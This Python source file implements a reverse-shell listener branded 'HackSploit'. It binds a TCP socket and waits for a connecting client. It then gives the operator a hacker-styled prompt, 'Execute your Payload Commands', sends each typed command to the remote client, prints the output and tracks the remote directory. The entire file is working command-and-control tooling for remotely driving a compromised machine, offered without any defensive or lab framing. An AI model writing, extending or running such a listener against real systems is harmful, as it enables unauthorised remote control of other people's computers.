"TCPServer - Server-side Scripts"
from colorama import Fore, init
import socket
import sys
from typing import Literal

__all__ = ['TCPServer']

GREEN_MESSAGE = f"""{Fore.WHITE}[%s] {Fore.LIGHTGREEN_EX}%s
{Fore.CYAN}
%s
"""

SYSTEMCOMMAND = ['echo', 'clear', 'cls', 'clean', 'help']


class TCPServer:
    def __init__(self, IP: str, PORT: str | int) -> None:
        self._IP = IP
        self._PORT = int(PORT) if isinstance(PORT, str) else PORT

        self.__socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.__socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        self.__currentDir = "~"

    def listen(self) -> None:
        try:
            self.__socket.bind((self._IP, self._PORT))
            print(GREEN_MESSAGE % ("*", "Connection Successful",
                                   f"""    {self._IP}:{self._PORT}\n    http://{self._IP}:{self._PORT}"""))
            self.__socket.listen(1)
            client, address = self.__socket.accept()
            res = client.recv(1024).decode()
            if res and res.strip().startswith("pwd"):
                self.__currentDir = res.replace("pwd", "").strip()

            print(GREEN_MESSAGE % ("+", "Connection Accepted",
                                   f"""    -> {address[0]}:{address[1]}"""))
            self._handleCommand(client, address)
        except ConnectionRefusedError:
            self.__writeMessage(f"Cannot connect to the Host '{self._IP}:{self._PORT}'. Host Refused to Connect", "error", "ConnectionRefusedError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionAbortedError:
            self.__writeMessage(f"Cannot connect to the IP '{self._IP}:{self._PORT}'. Connection Aborted", "error", "ConnectionAbortedError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionResetError:
            self.__writeMessage(f"Cannot connect to the IP '{self._IP}:{self._PORT}'. Connection Reset", "error", "ConnectionResetError: ")
            self.__socket.close()
            sys.exit(1)
        except ConnectionError:
            self.__writeMessage(f"Cannot connect to the IP '{self._IP}:{self._PORT}'", "error", "ConnectionError: ")
            self.__socket.close()
            sys.exit(1)
        except Exception as e:
            self.__writeMessage(f"{e}", "error", "Unhandled Error: ")
            self.__socket.close()
            sys.exit(1)

    def _handleCommand(self, client: socket.socket, address: tuple[str, int]):
        print(f"\033[2J\033[150000A", end="")
        self.__writeMessage("Execute your Payload Commands (type 'Help' to see available commands).", "message", status_indicator = "*")
        # print(
            # f"{Fore.WHITE}[*] {Fore.LIGHTGREEN_EX}Execute your Payload Commands (type 'Help' to see available commands).")
        print()  # \n gives rather large whitespace
        try:
            while True:
                input_string = self.__getTerminalString(address)
                command = input(input_string)
                if command.lower() in SYSTEMCOMMAND or command.lower().split(" ")[0] in SYSTEMCOMMAND:
                    returns = self._handleSystemCommand(command)
                    if not returns:
                        print()
                else:
                    returns = self._handleClientCommand(client, command)
                    if not returns:
                        print()
        except KeyboardInterrupt:
            self.__close(client)
            print(
                f"\n\n{Fore.CYAN}HackSpolit - Keep Thinking outside the Box, Keep Hacking.")
            sys.exit(0)

    def _handleSystemCommand(self, command: str):
        if command.lower() == 'help':
            print(f"{Fore.CYAN}Help is not implemented yet!!")  # ! For now
        elif command.lower() in ['cls', 'clear']:
            print(f"\033[2J\033[150000A", end="")
            return True
        elif command.lower() == 'clean':
            print(f"\033c", end="")
            return True
        elif command.lower().split(" ")[0] == 'echo':
            cmd = command.removeprefix("echo").strip()
            if cmd != '':
                print(f"{cmd}")
        else:
            print("Command is not available for now.")

    def _handleClientCommand(self, client: socket.socket, command: str):
        if len(command) > 0:
            if command.lower().strip() == 'pwd':
                command = 'cd'
            self.__sendMessage(client, command)
            if command.lower() == 'exit':
                self.__close(client)
                print(
                    f"\n{Fore.CYAN}HackSpolit - Keep Thinking outside the Box, Keep Hacking.")
                sys.exit(0)

            response = client.recv(1024).decode().strip()
            if response != '':
                if command.lower().startswith("cd") and command.lower().strip() != 'cd':
                    self.__currentDir = response
                    print(f"Directory Changed to {response}")
                else:
                    print(response)
        else:
            print(f"{Fore.CYAN}Empty command doesn't make sense.")

    def __getTerminalString(self, address: tuple[str, int], name: str = "HackSploit"):
        return f"┌──\033[1;34m({address[0]}:{address[1]})\033[1;37m - {name}\n│\033[1;35m({self.__currentDir})\033[1;37m\n└──$ \033[0;37m"

    def __close(self, client: socket.socket):
        try:
            client.close()
            self.__socket.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass

    def __sendMessage(self, client: socket.socket, string: str) -> None:
        bytes_sent = client.send(string.encode('utf-8'))
        if bytes_sent != len(string):
            self.__writeMessage('Failed to send all the data', 'error')
            return
        # self.__writeMessage("Data sent successfully!!!", "message")

    def __writeMessage(self, body: str, status: Literal['message', 'error'], heading = "", status_indicator: Literal['*', '+', '-'] = None):
        method = sys.stdout.write
        if status == 'message':
            head_color = Fore.GREEN
            body_color = Fore.LIGHTGREEN_EX
            if not status_indicator:
                status_indicator = "+"
        elif status == 'error':
            head_color = Fore.RED
            body_color = Fore.LIGHTRED_EX
            if not status_indicator:
                status_indicator = "-"
            method = sys.stderr.write
        method(f"{Fore.WHITE}{status_indicator} {head_color}{heading}{body_color}{body}")
